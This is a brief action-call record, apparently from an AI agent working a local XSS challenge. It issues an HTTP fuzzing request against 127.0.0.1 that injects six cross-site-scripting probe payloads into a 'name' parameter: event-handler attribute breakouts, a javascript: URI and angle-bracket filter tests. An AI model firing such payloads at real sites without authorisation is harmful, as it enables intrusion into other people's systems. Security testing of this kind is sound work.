# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"keyword":"solution-text","max-requests":6,"query":{"name":"{{params(payload)}}"},"url":"http://127.0.0.1:32816/page","variables":{"payload":["\" onclick=\"alert('XSS')","' onmouseover='alert('XSS')","javascript:alert('XSS')","\u003c","a\u003cb","\u003cb"]}},"identifier":"xss_filter_probe"}
```

